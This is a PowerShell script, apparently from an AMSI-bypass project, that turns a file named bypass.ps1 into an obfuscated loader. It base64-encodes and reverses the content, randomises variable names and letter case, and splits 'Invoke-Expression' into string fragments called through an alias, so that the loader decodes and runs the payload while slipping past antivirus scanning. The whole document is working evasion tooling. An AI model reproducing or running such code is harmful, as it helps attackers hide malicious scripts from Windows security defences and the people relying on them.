$content = Get-Content -raw C:\Users\mbzra\source\repos\Amsi-Hardware-BreakPoints\bypass.ps1
$filename = "C:\Users\mbzra\source\repos\Amsi-Hardware-BreakPoints\obfuscated.ps1"


Function Get-Randomtext
{
    param([int]$PasswordLength = 10)
 
    $CharacterSet = @{
            Lowercase   = (97..122) | Get-Random -Count 10 | % {[char]$_}
            Uppercase   = (65..90)  | Get-Random -Count 10 | % {[char]$_}
            Numeric     = (48..57)  | Get-Random -Count 10 | % {[char]$_}
    }
 
    #Frame Random Password from given character set
    $StringSet = $CharacterSet.Uppercase + $CharacterSet.Lowercase + $CharacterSet.Numeric 
 
    -join(Get-Random -Count $PasswordLength -InputObject $StringSet)
}


$obfuscatedName0 = Get-Randomtext;
$obfuscatedName1 = Get-Randomtext;
$obfuscatedName2 = Get-Randomtext;
$obfuscatedName3 = Get-Randomtext;
$obfuscatedName4 = Get-Randomtext;

$enc = [system.Text.Encoding]::ASCII
$base64 = [Convert]::ToBase64String($enc.GetBytes($content) )
$base64 = $b64 = "`"$base64`""
$base64rev = $b64.ToCharArray() ; [array]::Reverse($base64rev) ; $best64 = -join $base64rev 
$content =  '$'+$obfuscatedName0+' = '+ "$best64 ;"
$content = $content +'$'+$obfuscatedName1+' = $'+$obfuscatedName0+'.ToCharArray() ; [array]::Reverse($'+$obfuscatedName1+') ; $'+$obfuscatedName0+' -join $'+$obfuscatedName1+' 2>&1> $null ;'
$RandomCode = '$'+$obfuscatedName2+' = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("$'+$obfuscatedName1+'")) ;'
$RandomCode = ($RandomCode -split "" | %{if(@(0..1) | Get-Random){$_.toUpper()}else{$_.toLower()}}) -join "" 
$RandomIEX = (("iN"+"voK"+"e"+"-"+"eXP"+"re"+"sSi"+"oN" -split "(.{$(Get-Random(1..3))})" -ne "" | % { '"' + $_ + '"' + "+" }) -join "").toString().trimend("+")
$RandomCode = '$'+$obfuscatedName3+' = ' + $RandomIEX + ' ; New-Alias -name '+$obfuscatedName4+' -Value $'+$obfuscatedName3+' -Force ;'  + $RandomCode +' '+$obfuscatedName4+' $'+$obfuscatedName2+' ;'
$RandomCode = ($RandomCode -split "" | %{if(@(0..1) | Get-Random){$_.toUpper()}else{$_.toLower()}}) -join "" ; 
$content = $content + $RandomCode
Write-Host "[OK]" -ForegroundColor Green ;

$content | out-file $filename
